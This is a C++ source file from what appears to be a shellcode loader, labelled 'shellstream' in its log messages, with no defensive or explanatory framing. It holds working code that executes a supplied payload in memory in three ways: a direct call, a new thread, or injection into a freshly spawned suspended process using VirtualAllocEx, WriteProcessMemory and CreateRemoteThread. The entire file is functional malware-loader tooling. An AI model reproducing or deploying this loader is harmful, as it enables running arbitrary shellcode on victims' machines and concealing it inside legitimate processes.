#include "execute.h"

#include <windows.h>

#include <cstring>
#include <string>

#include "util.h"

namespace {

class HandleGuard {
 public:
  explicit HandleGuard(HANDLE handle = nullptr) : handle_(handle) {}
  ~HandleGuard() {
    if (handle_ && handle_ != INVALID_HANDLE_VALUE) {
      CloseHandle(handle_);
    }
  }
  HandleGuard(const HandleGuard&) = delete;
  HandleGuard& operator=(const HandleGuard&) = delete;

  HANDLE get() const { return handle_; }

 private:
  HANDLE handle_ = nullptr;
};

bool prepare_local_memory(const std::vector<uint8_t>& payload, LPVOID& memory) {
  if (payload.empty()) {
    return false;
  }

  LPVOID buffer = VirtualAlloc(nullptr, payload.size(),
                               MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
  if (!buffer) {
    util::debug_log(L"[shellstream] VirtualAlloc failed\n");
    return false;
  }

  std::memcpy(buffer, payload.data(), payload.size());

  DWORD old_protect = 0;
  if (!VirtualProtect(buffer, payload.size(), PAGE_EXECUTE_READ, &old_protect)) {
    util::debug_log(L"[shellstream] VirtualProtect failed\n");
    VirtualFree(buffer, 0, MEM_RELEASE);
    return false;
  }

  FlushInstructionCache(GetCurrentProcess(), buffer, payload.size());
  memory = buffer;
  return true;
}

bool run_thread(LPVOID memory) {
  HANDLE thread = CreateThread(nullptr, 0,
                               reinterpret_cast<LPTHREAD_START_ROUTINE>(memory),
                               nullptr, 0, nullptr);
  if (!thread) {
    util::debug_log(L"[shellstream] CreateThread failed\n");
    return false;
  }

  const DWORD wait_result = WaitForSingleObject(thread, INFINITE);
  CloseHandle(thread);
  if (wait_result != WAIT_OBJECT_0) {
    return false;
  }
  // Keep the loader process alive: shellcode may have returned after spawning
  // its own worker threads, which would otherwise die with this process.
  Sleep(INFINITE);
  return true;
}

bool run_spawn(const LoaderConfig& config, const std::vector<uint8_t>& payload) {
  if (config.target_process.empty() || payload.empty()) {
    return false;
  }

  std::vector<wchar_t> command_line(config.target_process.begin(),
                                    config.target_process.end());
  command_line.push_back(L'\0');

  STARTUPINFOW startup{};
  startup.cb = sizeof(startup);
  PROCESS_INFORMATION process_info{};

  if (!CreateProcessW(nullptr, command_line.data(), nullptr, nullptr, FALSE,
                      CREATE_SUSPENDED, nullptr, nullptr, &startup,
                      &process_info)) {
    util::debug_log(L"[shellstream] CreateProcessW failed\n");
    return false;
  }

  HandleGuard process(process_info.hProcess);
  HandleGuard main_thread(process_info.hThread);

  LPVOID remote_memory = VirtualAllocEx(
      process.get(), nullptr, payload.size(), MEM_COMMIT | MEM_RESERVE,
      PAGE_READWRITE);
  if (!remote_memory) {
    util::debug_log(L"[shellstream] VirtualAllocEx failed\n");
    TerminateProcess(process.get(), 1);
    return false;
  }

  bool success = false;
  SIZE_T written = 0;
  if (WriteProcessMemory(process.get(), remote_memory, payload.data(),
                         payload.size(), &written) &&
      written == payload.size()) {
    DWORD old_protect = 0;
    if (VirtualProtectEx(process.get(), remote_memory, payload.size(),
                         PAGE_EXECUTE_READ, &old_protect)) {
      HANDLE remote_thread = CreateRemoteThread(
          process.get(), nullptr, 0,
          reinterpret_cast<LPTHREAD_START_ROUTINE>(remote_memory), nullptr, 0,
          nullptr);
      if (remote_thread) {
        HandleGuard remote_guard(remote_thread);
        ResumeThread(main_thread.get());
        WaitForSingleObject(remote_guard.get(), INFINITE);
        success = true;
      } else {
        util::debug_log(L"[shellstream] CreateRemoteThread failed\n");
      }
    } else {
      util::debug_log(L"[shellstream] VirtualProtectEx failed\n");
    }
  } else {
    util::debug_log(L"[shellstream] WriteProcessMemory failed\n");
  }

  if (!success) {
    VirtualFreeEx(process.get(), remote_memory, 0, MEM_RELEASE);
    TerminateProcess(process.get(), 1);
  }

  return success;
}

}  // namespace

namespace execute {

bool run_payload(const LoaderConfig& config,
                 const std::vector<uint8_t>& payload) {
  if (payload.empty()) {
    return false;
  }

  switch (config.execution) {
    case ExecutionMethod::Self: {
      LPVOID memory = nullptr;
      if (!prepare_local_memory(payload, memory)) {
        return false;
      }
      auto entry = reinterpret_cast<void (*)()>(memory);
      entry();
      // Keep the loader process alive if the shellcode spawns its own threads.
      Sleep(INFINITE);
      return true;
    }

    case ExecutionMethod::Thread: {
      LPVOID memory = nullptr;
      if (!prepare_local_memory(payload, memory)) {
        return false;
      }
      return run_thread(memory);
    }

    case ExecutionMethod::Spawn:
      return run_spawn(config, payload);

    default:
      return false;
  }
}

}  // namespace execute
